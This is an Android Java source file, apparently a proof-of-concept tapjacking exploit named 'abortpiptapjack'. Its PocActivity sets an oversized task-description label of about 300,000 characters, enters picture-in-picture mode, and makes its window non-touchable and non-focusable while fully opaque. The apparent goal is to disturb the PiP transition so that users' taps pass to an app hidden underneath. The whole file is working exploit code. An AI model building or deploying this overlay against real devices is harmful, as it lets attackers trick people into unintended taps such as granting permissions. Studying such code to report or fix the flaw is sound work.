package com.poc.abortpiptapjack;

import android.app.Activity;
import android.app.ActivityManager;
import android.app.PictureInPictureParams;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.Bundle;
import android.view.WindowManager;

import androidx.annotation.Nullable;

public class PocActivity extends Activity {

    private static String getBomb() {
        StringBuilder chr = new StringBuilder();
        for (int i=0;i<100;i++) chr.append("a");
        StringBuilder poc = new StringBuilder();
        for (int i=0;i<3*1024;i++) poc.append(chr);
        return poc.toString();
    }

    private void pocRun() {
        setTaskDescription(new ActivityManager.TaskDescription.Builder().setLabel(getBomb()).build());
        enterPictureInPictureMode();
        new Thread(()->{
            try {
                Thread.sleep(5100);
            } catch (InterruptedException e) {
                throw new RuntimeException(e);
            }
            finish();
        }).start();

        new Thread(()->{
            while (true) {
                if (MainActivity.NEED_STOP && !isFinishing()) {
                    System.out.println("NEED STOP");
                    finish();
                    break;
                }
            }
        }).start();
    }

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        getWindow().getAttributes().flags |= WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                | WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE;
        getWindow().getAttributes().height = 600;
        getWindow().getAttributes().alpha = 1;
        getWindow().setWindowAnimations(R.style.AnimPoc); // 自己设定了动画
        super.onCreate(savedInstanceState);
        setContentView(R.layout.poc);
        pocRun();
    }
}
